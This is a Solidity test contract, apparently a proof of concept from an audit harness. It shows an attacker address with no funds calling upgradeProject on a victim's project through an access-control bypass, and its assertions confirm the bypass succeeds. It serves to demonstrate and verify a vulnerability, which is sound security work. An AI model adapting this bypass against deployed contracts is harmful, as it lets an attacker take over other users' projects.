// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_219_L08_r1 is ExhibitHarness {
    address internal constant VICTIM = address(0xB0B);
    address internal constant ATTACKER = address(0xBAD);

    function _setupVictimProject(bytes32 pid) internal returns (bytes32 reqId) {
        vm.prank(VICTIM);
        reqId = blueprint.createProjectIDAndDeploymentRequest(
            pid,
            "base64Proposal",
            "https://server.example"
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        bytes32 pid = bytes32(uint256(0x123456));
        bytes32 reqId = _setupVictimProject(pid);
        require(reqId != bytes32(0), "victim project setup failed");

        assertEq(mockToken.balanceOf(ATTACKER), 0, "attacker should need no funds");

        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", pid);
        vm.prank(ATTACKER);
        bool ok = _bypass("anyoneUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed: arbitrary EOA cannot upgradeProject");
    }
}
